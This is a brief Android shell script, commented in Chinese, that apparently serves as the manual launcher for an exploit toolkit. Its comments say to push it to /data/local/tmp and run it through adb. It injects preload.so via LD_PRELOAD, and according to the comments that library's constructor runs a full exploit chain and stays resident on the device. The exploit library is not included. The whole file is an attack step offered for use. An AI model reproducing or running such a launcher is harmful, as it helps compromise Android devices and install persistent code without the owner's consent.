#!/system/bin/sh
# 手动验证注入（等价于 AAK 启动器做的事）：推送到 /data/local/tmp/run.sh 后
#   adb shell "sh /data/local/tmp/run.sh"
# preload.so 的构造函数会跑完整利用链并常驻，本进程不会再返回。
exec env LD_PRELOAD=/data/local/tmp/preload.so /system/bin/sh -c 'echo exploit_triggered'
